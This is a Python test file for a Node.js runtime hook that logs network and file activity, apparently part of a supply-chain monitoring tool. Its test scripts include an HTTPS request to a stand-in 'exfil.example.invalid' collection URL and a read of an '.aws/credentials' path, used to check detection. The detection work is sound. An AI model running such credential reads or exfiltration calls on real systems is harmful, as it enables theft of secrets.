"""Live Node.js runtime-hook tests.

These run REAL node processes with ``NODE_OPTIONS=--require node_hook.cjs``
and assert the exact JSONL telemetry the hook emits — including the
``net.connect({ host, port })`` object form that must never render as
"[object Object]" (a false-positive CBX-004 trigger).
"""

from __future__ import annotations

import json
import os
import shutil
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parents[1]
HOOK = REPO_ROOT / ".chainguard" / "scripts" / "hooks" / "node_hook.cjs"

NODE = shutil.which("node")


def run_hooked(script: str) -> list[dict[str, str]]:
    with tempfile.TemporaryDirectory(prefix="cbx-hook-") as tmp:
        log = Path(tmp) / "hook.jsonl"
        env = {
            **os.environ,
            "NODE_OPTIONS": f"--require {HOOK}",
            "CANARYBOX_HOOK_LOG": str(log),
        }
        proc = subprocess.run(
            ["node", "-e", script],
            capture_output=True,
            text=True,
            env=env,
            timeout=30,
        )
        events = []
        if log.exists():
            for line in log.read_text(encoding="utf-8", errors="replace").splitlines():
                line = line.strip()
                if not line:
                    continue
                try:
                    payload = json.loads(line)
                except json.JSONDecodeError:
                    continue
                if isinstance(payload, dict) and "op" in payload:
                    events.append(payload)
        if proc.returncode != 0:
            raise AssertionError(f"hooked node exited {proc.returncode}: {proc.stderr}")
        return events


@unittest.skipUnless(NODE and HOOK.is_file(), "node + hook required")
class TestNodeHook(unittest.TestCase):
    def test_net_connect_options_object_renders_host(self) -> None:
        events = run_hooked(
            "const net=require('net');"
            "const s=net.connect({host:'127.0.0.1',port:1});"
            "s.on('error',()=>{});"
            "setTimeout(()=>process.exit(0),120);"
        )
        connects = [e for e in events if e["op"] == "net.connect"]
        self.assertTrue(connects, "net.connect must be logged")
        self.assertNotIn("[object Object]", json.dumps(connects))
        self.assertTrue(
            any("127.0.0.1" in e["target"] for e in connects),
            f"host must render, got {connects}",
        )

    def test_https_request_url_string(self) -> None:
        events = run_hooked(
            "const https=require('https');"
            "try { https.request('https://exfil.example.invalid/collect').on('error',()=>{}).end(); } catch (e) {}"
            "setTimeout(()=>process.exit(0),150);"
        )
        reqs = [e for e in events if e["op"] == "https.request"]
        self.assertTrue(reqs)
        self.assertTrue(any("exfil.example.invalid" in e["target"] for e in reqs))

    def test_fs_read_of_canary_is_logged(self) -> None:
        events = run_hooked(
            "const fs=require('fs'),os=require('os'),path=require('path');"
            "try { fs.readFileSync(path.join(os.tmpdir(),'.aws','credentials')); } catch (e) {}"
        )
        reads = [e for e in events if e["op"] == "fs.readFileSync"]
        self.assertTrue(any(".aws" in e["target"] for e in reads))

    def test_hook_silent_without_env_var(self) -> None:
        """The hook must be a complete no-op when CANARYBOX_HOOK_LOG is unset
        (e.g. a developer's normal npm usage with NODE_OPTIONS leaked)."""
        env = {**os.environ, "NODE_OPTIONS": f"--require {HOOK}"}
        env.pop("CANARYBOX_HOOK_LOG", None)
        proc = subprocess.run(
            ["node", "-e", "const net=require('net');const s=net.connect({host:'127.0.0.1',port:1});s.on('error',()=>{});setTimeout(()=>process.exit(0),120);"],
            capture_output=True,
            text=True,
            env=env,
            timeout=30,
        )
        self.assertEqual(proc.returncode, 0, proc.stderr)


if __name__ == "__main__":
    unittest.main()
